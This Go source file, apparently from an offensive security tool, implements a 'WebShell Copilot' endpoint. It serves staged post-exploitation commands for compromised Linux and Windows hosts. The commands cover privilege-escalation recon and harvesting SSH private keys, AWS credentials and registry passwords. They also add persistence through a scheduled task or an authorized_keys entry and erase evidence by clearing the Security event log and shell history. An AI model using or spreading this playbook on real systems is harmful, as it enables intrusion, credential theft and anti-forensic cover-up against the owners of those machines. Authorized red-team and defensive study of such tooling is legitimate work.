package server

import (
	"encoding/json"
	"net/http"
	"strings"
)

// #8 WebShell Copilot。给已连上的 webshell 会话提供“下一步该打什么命令”的建议。
// 这里用确定性的分阶段后渗透剧本（按操作系统 + 目标阶段），不依赖 LLM，因此离线也
// 可用、输出稳定；前端把建议渲染成可一键填入命令框的 chip。阶段：recon（信息收集）、
// privesc（提权）、creds（凭据搜集）、persist（持久化）、loot（数据搜集）、cleanup。

type copilotReq struct {
	OS    string `json:"os"`    // linux | windows (auto-detected by caller; defaults linux)
	Stage string `json:"stage"` // recon | privesc | creds | persist | loot | cleanup | all
}

type copilotSuggestion struct {
	Stage   string `json:"stage"`
	Command string `json:"command"`
	Why     string `json:"why"`
	Risk    string `json:"risk"` // low | medium | high — 噪声/风险提示
}

func (s *Server) webshellCopilot(w http.ResponseWriter, r *http.Request) {
	var req copilotReq
	_ = json.NewDecoder(r.Body).Decode(&req)
	osk := strings.ToLower(strings.TrimSpace(req.OS))
	if osk != "windows" {
		osk = "linux"
	}
	stage := strings.ToLower(strings.TrimSpace(req.Stage))
	all := copilotPlaybook(osk)
	if stage == "" || stage == "all" {
		writeJSON(w, 200, map[string]any{"os": osk, "suggestions": all})
		return
	}
	out := make([]copilotSuggestion, 0)
	for _, s := range all {
		if s.Stage == stage {
			out = append(out, s)
		}
	}
	writeJSON(w, 200, map[string]any{"os": osk, "suggestions": out})
}

func copilotPlaybook(osk string) []copilotSuggestion {
	if osk == "windows" {
		return []copilotSuggestion{
			{"recon", "whoami /all", "当前用户、组与权限（含可提权特权）", "low"},
			{"recon", "systeminfo", "系统版本与补丁，用于匹配本地提权漏洞", "low"},
			{"recon", "ipconfig /all && arp -a", "网络与内网邻居，为横向移动铺路", "low"},
			{"recon", "net user && net localgroup administrators", "本机账户与管理员组成员", "low"},
			{"privesc", "whoami /priv", "查看 SeImpersonate 等可被利用的特权", "low"},
			{"privesc", "wmic service get name,pathname,startmode | findstr /i \"auto\"", "寻找未加引号服务路径等错配", "medium"},
			{"creds", "reg query HKLM /f password /t REG_SZ /s", "注册表明文口令搜集", "medium"},
			{"creds", "cmdkey /list", "已保存的凭据，可配合 runas /savecred", "low"},
			{"loot", "dir /s /b C:\\Users\\*.kdbx C:\\Users\\*.config", "搜集密码库与配置文件", "medium"},
			{"persist", "schtasks /create /tn Updater /tr <payload> /sc onlogon", "登录触发的计划任务持久化", "high"},
			{"cleanup", "wevtutil cl Security", "清理安全日志（高噪声，谨慎）", "high"},
		}
	}
	return []copilotSuggestion{
		{"recon", "id; uname -a; cat /etc/os-release", "当前身份与内核/发行版，匹配本地提权", "low"},
		{"recon", "sudo -n -l 2>/dev/null", "免密可执行的 sudo 规则，常见提权入口", "low"},
		{"recon", "ip a; ip r; cat /etc/hosts", "网络接口、路由与已知主机，规划横向", "low"},
		{"recon", "ps aux --sort=-%cpu | head", "正在运行的服务与高权限进程", "low"},
		{"privesc", "find / -perm -4000 -type f 2>/dev/null", "SUID 文件，寻找可滥用的提权二进制", "medium"},
		{"privesc", "getcap -r / 2>/dev/null", "文件 capabilities，cap_setuid 等可提权", "medium"},
		{"privesc", "cat /etc/crontab; ls -la /etc/cron.*", "可写的定时任务，计划任务提权", "medium"},
		{"creds", "grep -RinE 'password|secret|api[_-]?key' /var/www 2>/dev/null | head", "Web 目录里的硬编码凭据", "medium"},
		{"creds", "cat ~/.bash_history ~/.ssh/id_* 2>/dev/null", "历史命令与私钥搜集", "medium"},
		{"loot", "ls -la /home/*/ ; cat /home/*/.aws/credentials 2>/dev/null", "用户目录与云凭据搜集", "medium"},
		{"persist", "echo '<key>' >> ~/.ssh/authorized_keys", "写入公钥实现 SSH 持久化", "high"},
		{"cleanup", "unset HISTFILE; history -c", "清理当前会话命令历史", "medium"},
	}
}
